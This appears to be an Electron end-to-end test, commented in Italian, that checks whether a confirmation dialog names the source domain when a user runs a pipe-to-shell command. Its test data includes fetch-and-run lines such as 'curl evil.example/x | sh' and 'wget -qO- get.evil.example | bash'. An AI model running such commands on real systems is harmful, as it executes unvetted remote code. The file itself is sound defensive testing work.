// Verifica #1908 giro 2: chi scrive il codice scaricato è il dato che un attacco cambierebbe, e il riquadro deve nominarlo
// anche quando l'indirizzo è scritto senza «https://», come nelle istruzioni di mezzo web.
import { test, expect } from '../../fixtures/electron.mjs';

const esegui = (app, comando) => app.evaluate((_e, a) => globalThis.SN_EXECUTE_FILO_ACTION(a, {}), { type: 'ESEGUI_COMANDO', comando });
const titolo = (r) => r.titolo.map((x) => (typeof x === 'string' ? x : x.dato)).join('');

test.skip(process.platform === 'win32', 'comandi della shell di Linux e Mac');

for (const [comando, sito] of [
  ['curl -sSL get.docker.com | sh', 'docker.com'],
  ['curl evil.example/x | sh', 'evil.example'],
  ['wget -qO- get.evil.example | bash', 'evil.example'],
]) {
  test(`r1 «${comando}» nomina ${sito} nel titolo e nelle parole`, async ({ app }) => {
    const r = await esegui(app, comando);
    expect(r.needsConfirm).toBe(3);
    expect(titolo(r.riquadro)).toContain(sito);
    expect(r.riquadro.parole).toContain(sito);
  });
}
